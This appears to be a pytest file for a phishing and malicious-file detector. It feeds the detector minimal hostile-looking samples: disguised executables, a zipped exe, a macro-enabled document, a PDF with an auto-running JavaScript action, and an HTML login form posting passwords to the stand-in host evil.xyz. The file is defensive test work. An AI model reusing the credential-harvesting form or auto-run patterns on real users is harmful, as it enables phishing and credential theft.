import io
import zipfile

from phishguard.file_analyzer import analyze_file
from phishguard.verdict import DANGER, SAFE, SUSPICIOUS

PE = b"MZ\x90\x00\x03\x00\x00\x00" + b"\x00" * 56 + b"This program cannot be run in DOS mode" + b"\x00" * 200


def _zip(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, content in files.items():
            zf.writestr(name, content)
    return buf.getvalue()


def test_double_extension_exe_is_danger():
    assert analyze_file(PE, "invoice.pdf.exe").level == DANGER


def test_exe_disguised_as_video_is_danger():
    assert analyze_file(PE, "video.mp4").level == DANGER


def test_zip_with_exe_inside():
    v = analyze_file(_zip({"setup.exe": PE, "readme.txt": b"hi"}), "files.zip")
    assert v.level in (SUSPICIOUS, DANGER)


def test_html_password_form_external():
    html = b"""<html><body><form action="http://evil.xyz/login.php" method="post">
    <input type="text" name="login"><input type="password" name="pass"></form></body></html>"""
    v = analyze_file(html, "Kaspi_login.html", check_urls=False)
    assert v.level in (SUSPICIOUS, DANGER)


def test_plain_text_is_safe():
    v = analyze_file(b"hello", "notes.txt")
    assert v.level == SAFE
    assert v.details["sha256"]


def test_pdf_with_javascript_openaction():
    pdf = b"%PDF-1.4\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n2 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj\n%%EOF"
    assert analyze_file(pdf, "doc.pdf").level in (SUSPICIOUS, DANGER)


def test_docx_with_macros():
    data = _zip({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w:document/>",
                 "word/vbaProject.bin": b"\xd0\xcf\x11\xe0fake"})
    assert analyze_file(data, "contract.docm").level in (SUSPICIOUS, DANGER)


def test_garbage_does_not_crash():
    v = analyze_file(b"PK\x03\x04garbage", "broken.zip")
    assert v.kind == "file"
